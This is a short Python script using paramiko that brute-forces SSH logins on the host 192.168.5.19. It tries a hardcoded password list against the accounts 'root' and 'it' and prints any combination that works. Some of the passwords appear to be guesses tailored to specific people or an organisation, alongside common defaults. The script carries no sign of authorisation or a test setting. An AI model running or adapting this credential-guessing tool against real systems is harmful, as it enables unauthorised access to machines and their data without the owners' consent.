import paramiko
import sys

def test_ssh(host, username, password):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(host, username=username, password=password, timeout=2)
        return True
    except:
        return False
    finally:
        client.close()

host = "192.168.5.19"
passwords = [
    "Kamalatul92", "Ariffend!93", "Ariffend193", "nexhub-secure-root-2025", 
    "123456", "admin", "password", "root", "manager123", "neteng123", 
    "cabanga123", "admin123", "root123", "12345678"
]
users = ["root", "it"]

print(f"Scanning {host}...")
for password in passwords:
    for user in users:
        sys.stdout.write(f"Trying {user}:{password}... ")
        sys.stdout.flush()
        if test_ssh(host, user, password):
            print("FOUND!")
            print(f"\nSUCCESS: {user}:{password}")
            sys.exit(0)
        else:
            print("Failed")

print("\nNo credentials found.")
sys.exit(1)
